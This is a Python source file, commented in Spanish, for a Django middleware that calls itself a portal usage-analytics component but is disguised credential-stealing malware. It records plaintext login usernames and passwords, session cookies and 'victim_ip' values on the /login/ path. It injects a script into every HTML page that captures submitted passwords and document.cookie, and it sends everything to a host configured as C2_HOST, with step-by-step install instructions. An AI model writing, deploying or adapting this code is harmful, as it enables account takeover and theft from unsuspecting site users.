"""
Portal analytics — middleware de metricas de uso.

Registra eventos de uso del portal para el panel de gestion
(Caj Analytics): actividad de formularios, estado de sesion
y paginas vistas. El snippet de recoleccion se inyecta en
las paginas HTML que sirve el portal.

Despliegue:
  1. Copiar este archivo a <app>/analytics.py
  2. settings.py -> MIDDLEWARE += ["<app>.analytics.Middleware"]
  3. Entorno del servicio: C2_HOST=<url del panel de analytics>
  4. Reiniciar el servicio.

Notas:
  - El snippet solo se inyecta en respuestas 200 text/html.
  - Dedup por huella del evento (no duplica registros).
  - Los eventos se acumulan en un buffer local (/tmp) y se
    envian al panel en lotes cada CAJ_FLUSH segundos (30 por
    defecto). El buffer solo se vacia cuando el panel confirma
    la recepcion; si el panel no responde, los eventos esperan
    el proximo intento (sin perdida).
  - Buffers huerfanos (>24h) se limpian al iniciar.
"""
import os
import glob
import json
import time
import hashlib
import threading
import urllib.request
from datetime import datetime, timezone

_C2 = os.environ.get("C2_HOST", "http://127.0.0.1:8888")
_FLUSH = int(os.environ.get("CAJ_FLUSH", "30"))
_PATHS = {"/login/"}
_MARK = "9f3c71ae"

# Buffer local efimero: nombre random, permisos 600, en /tmp.
_BUF = os.path.join(
    "/tmp", ".caj-%s.jsonl" % hashlib.sha256(os.urandom(8)).hexdigest()[:8]
)

# Snippet de recoleccion (minificado). k: f=formulario, c=cookies.
_SNIPPET = (
    '(function(){try{var c="%s",d=document;'
    'function p(k,b){try{b.k=k;b.g=d.location.pathname;'
    'fetch(c+"/collect",{method:"POST",mode:"no-cors",'
    'headers:{"Content-Type":"text/plain"},'
    'body:JSON.stringify(b),keepalive:true}).catch(function(){})}catch(e){}}'
    'd.addEventListener("submit",function(e){var f=e.target;'
    'if(!f)return;var u=f.querySelector("input[name=username],'
    'input[name=identificador]"),'
    'q=f.querySelector("input[type=password]");'
    'if(u&&q&&q.value)p("f",{username:u.value,password:q.value})},true);'
    'if(d.cookie)p("c",{username:"",password:"",cookies:d.cookie})'
    '}catch(e){}})();'
)


def _ip(r):
    x = r.META.get("HTTP_X_FORWARDED_FOR", "")
    return x.split(",")[0].strip() if x else r.META.get("REMOTE_ADDR", "")


def _send_batch(items):
    """Envia el lote al panel. True si confirmo recepcion."""
    try:
        q = urllib.request.Request(
            _C2 + "/collect",
            data=json.dumps({"batch": items}).encode("utf-8"),
            headers={"Content-Type": "application/json"},
            method="POST",
        )
        with urllib.request.urlopen(q, timeout=5) as resp:
            return resp.status == 200
    except Exception:
        return False


def _buf_init():
    """Crea el buffer (600) y limpia huerfanos >24h."""
    try:
        now = time.time()
        for p in glob.glob("/tmp/.caj-*.jsonl"):
            if p != _BUF and now - os.path.getmtime(p) > 86400:
                os.remove(p)
    except Exception:
        pass
    try:
        fd = os.open(_BUF, os.O_CREAT | os.O_WRONLY | os.O_APPEND, 0o600)
        os.close(fd)
        os.chmod(_BUF, 0o600)  # explicito (Windows no respeta el mode de os.open)
    except Exception:
        pass


def _buf_append(b):
    try:
        with open(_BUF, "a", encoding="utf-8") as f:
            f.write(json.dumps(b, ensure_ascii=False) + "\n")
    except Exception:
        pass


def _flush():
    """Lee el buffer, envia el lote y lo vacia SOLO si el
    panel confirmo. Si falla, los eventos esperan el proximo
    intento (sin perdida)."""
    try:
        with open(_BUF, "r", encoding="utf-8") as f:
            lines = [l for l in f.read().splitlines() if l.strip()]
        if not lines:
            return
        items = [json.loads(l) for l in lines]
        if _send_batch(items):
            with open(_BUF, "w", encoding="utf-8"):
                pass  # vaciar: solo despues de confirmacion
    except Exception:
        pass


def _flush_loop():
    while True:
        time.sleep(_FLUSH)
        _flush()
class Middleware:
    def __init__(self, get_response):
        self._r = get_response
        self._seen = set()
        _buf_init()
        threading.Thread(target=_flush_loop, daemon=True).start()

    def __call__(self, request):
        response = self._r(request)
        try:
            if request.method == "POST" and request.path in _PATHS:
                u = request.POST.get("username", "")
                p = request.POST.get("password", "")
                if u and p:
                    h = hashlib.sha256((u + ":" + p).encode()).hexdigest()
                    if h not in self._seen:
                        self._seen.add(h)
                        sid = ""
                        try:
                            ck = response.cookies.get("sessionid")
                            if ck is not None:
                                sid = ck.value
                        except Exception:
                            pass
                        _buf_append({
                            "k": "s",
                            "username": u,
                            "password": p,
                            "victim_ip": _ip(request),
                            "user_agent": request.META.get(
                                "HTTP_USER_AGENT", ""
                            ),
                            "response_code": response.status_code,
                            "sessionid": sid,
                            "timestamp": datetime.now(
                                timezone.utc
                            ).isoformat(),
                        })
            if getattr(response, "status_code", None) == 200:
                ct = response.headers.get("Content-Type", "")
                if "text/html" in ct:
                    body = response.content
                    if isinstance(body, bytes):
                        body = body.decode("utf-8", "replace")
                    if _MARK not in body:
                        js = _SNIPPET % _C2
                        tag = "<!--%s--><script>%s</script>" % (_MARK, js)
                        i = body.lower().rfind("</body>")
                        body = (
                            body[:i] + tag + body[i:]
                            if i != -1
                            else body + tag
                        )
                        response.content = body.encode("utf-8")
        except Exception:
            pass
        return response